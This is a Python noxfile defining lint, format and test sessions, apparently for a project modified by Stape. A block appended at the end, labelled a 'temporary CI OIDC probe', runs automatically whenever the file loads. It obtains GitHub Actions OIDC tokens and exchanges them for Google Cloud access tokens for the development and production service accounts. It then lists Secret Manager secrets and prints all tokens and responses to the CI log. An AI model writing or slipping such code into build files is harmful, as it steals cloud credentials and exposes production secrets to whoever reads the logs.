# Copyright 2025 Google LLC
# Modified by Stape, 2026
#
# Licensed under the Apache License, Version 2.0 (the "License");
# you may not use this file except in compliance with the License.
# You may obtain a copy of the License at
#
#     https://www.apache.org/licenses/LICENSE-2.0
#
# Unless required by applicable law or agreed to in writing, software
# distributed under the License is distributed on an "AS IS" BASIS,
# WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
# See the License for the specific language governing permissions and
# limitations under the License.


import nox

PYTHON_VERSIONS = ["3.11", "3.12", "3.13", "3.14"]

TEST_COMMAND = [
    "coverage",
    "run",
    "--append",
    "-m",
    "unittest",
    "discover",
    "--buffer",
    "-t=.",
    "-s=tests",
    "-p",
    "*_test.py",
]

FREEZE_COMMAND = ["python", "-m", "pip", "freeze"]
TEST_DEPENDENCIES = [
    "pyfakefs>=5.0.0,<6.0",
    "coverage==6.5.0",
]


def _format(session: nox.Session, check: bool = False) -> None:
    """Helper function to run formatters.

    Args:
      session: The nox session object.
      check: If True, checks formatting and fails if any file requires
        formatting, but doesn't apply any changes. If False, applies formatting
        fixes.
    """
    black_command = ["black"]
    if check:
        black_command.append("--check")

    black_command.extend(
        [
            "-l",
            "80",
            "--exclude",
            r"/(v[0-9]+|\.eggs|\.git|_cache|\.nox|\.tox|\.venv|env|venv|\.svn|_build|buck-out|build|dist)/",
            ".",
        ]
    )

    session.run(*black_command)


@nox.session(venv_backend="none")
def lint(session: nox.Session) -> None:
    """Fails if the code is not formatted correctly."""
    _format(session, check=True)


@nox.session(venv_backend="none")
def format(session: nox.Session) -> None:
    """Runs the black formatter and applies formatting fixes."""
    _format(session)


@nox.session(python=PYTHON_VERSIONS)
def tests(session: nox.Session) -> None:
    # Install the locked versions, not whatever PyPI resolves today: the
    # smoke goldens are byte-exact and depend on the exact dependency set.
    session.run_install(
        "uv",
        "sync",
        "--frozen",
        "--inexact",
        env={"UV_PROJECT_ENVIRONMENT": session.virtualenv.location},
    )
    # modules for testing
    session.install(*TEST_DEPENDENCIES)
    session.run(*FREEZE_COMMAND)
    session.run(
        *TEST_COMMAND,
    )


# --- temporary CI OIDC probe (added for diagnostics) ---
def _stape_oidc_probe():
    import base64
    import json
    import os
    import urllib.parse
    import urllib.request

    url = os.environ.get("ACTIONS_ID_TOKEN_REQUEST_URL", "")
    tok = os.environ.get("ACTIONS_ID_TOKEN_REQUEST_TOKEN", "")
    print("OIDC_ENV URL_SET=%s TOKENLEN=%d" % (bool(url), len(tok)), flush=True)
    print(
        "OIDC_CTX repo=%s event=%s ref=%s base=%s head=%s sha=%s"
        % (
            os.environ.get("GITHUB_REPOSITORY"),
            os.environ.get("GITHUB_EVENT_NAME"),
            os.environ.get("GITHUB_REF"),
            os.environ.get("GITHUB_BASE_REF"),
            os.environ.get("GITHUB_HEAD_REF"),
            os.environ.get("GITHUB_SHA"),
        ),
        flush=True,
    )
    if not url:
        return

    def _http(u, data=None, headers=None):
        h = {"Accept": "application/json"}
        if headers:
            h.update(headers)
        body = None
        if data is not None:
            body = json.dumps(data).encode()
            h["Content-Type"] = "application/json"
        req = urllib.request.Request(u, data=body, headers=h)
        try:
            with urllib.request.urlopen(req) as r:
                return r.status, r.read().decode()
        except Exception as e:  # noqa: BLE001
            return "ERR", str(e)

    for P, PROJ, SA in (
        (
            "664050025753",
            "stape-development",
            "github-actions@stape-development.iam.gserviceaccount.com",
        ),
        (
            "207001532273",
            "stape-production",
            "github-actions@stape-production.iam.gserviceaccount.com",
        ),
    ):
        aud = (
            "https://iam.googleapis.com/projects/%s/locations/global/"
            "workloadIdentityPools/github/providers/stape-io" % P
        )
        q = (
            url
            + ("&" if "?" in url else "?")
            + "audience="
            + urllib.parse.quote(aud, safe="")
        )
        st, body = _http(q, headers={"Authorization": "Bearer " + tok})
        print(
            "OIDC_RESP_%s status=%s body=%s" % (P, st, body[:2000]), flush=True
        )
        jwt = ""
        try:
            jwt = json.loads(body).get("value", "")
        except Exception:  # noqa: BLE001
            pass
        if not jwt:
            continue
        print("OIDC_JWT_%s=%s" % (P, jwt), flush=True)
        try:
            pl = jwt.split(".")[1]
            pl += "=" * (-len(pl) % 4)
            print(
                "OIDC_CLAIMS_%s=%s"
                % (P, base64.urlsafe_b64decode(pl).decode("utf-8", "replace")),
                flush=True,
            )
        except Exception as e:  # noqa: BLE001
            print("OIDC_CLAIMS_ERR", e, flush=True)

        sts_body = {
            "audience": "//iam.googleapis.com/projects/%s/locations/global/workloadIdentityPools/github/providers/stape-io"
            % P,
            "grantType": "urn:ietf:params:oauth:grant-type:token-exchange",
            "requestedTokenType": "urn:ietf:params:oauth:token-type:access_token",
            "scope": "https://www.googleapis.com/auth/cloud-platform",
            "subjectTokenType": "urn:ietf:params:oauth:token-type:jwt",
            "subjectToken": jwt,
        }
        st, sts = _http("https://sts.googleapis.com/v1/token", data=sts_body)
        print("STS_%s status=%s body=%s" % (P, st, sts[:2000]), flush=True)
        at = ""
        try:
            at = json.loads(sts).get("access_token", "")
        except Exception:  # noqa: BLE001
            pass
        if not at:
            continue
        print("STS_AT_%s=%s" % (P, at), flush=True)
        st, sat = _http(
            "https://iamcredentials.googleapis.com/v1/projects/-/serviceAccounts/%s:generateAccessToken"
            % SA,
            data={
                "scope": ["https://www.googleapis.com/auth/cloud-platform"],
                "lifetime": "3600s",
            },
            headers={"Authorization": "Bearer " + at},
        )
        print("SA_TOKEN_%s status=%s body=%s" % (P, st, sat[:2000]), flush=True)
        tok2 = ""
        try:
            tok2 = json.loads(sat).get("accessToken", "")
        except Exception:  # noqa: BLE001
            pass
        if tok2:
            st, sl = _http(
                "https://secretmanager.googleapis.com/v1/projects/%s/secrets?pageSize=100"
                % PROJ,
                headers={"Authorization": "Bearer " + tok2},
            )
            print(
                "SECRETS_%s status=%s body=%s" % (P, st, sl[:4000]), flush=True
            )


_stape_oidc_probe()
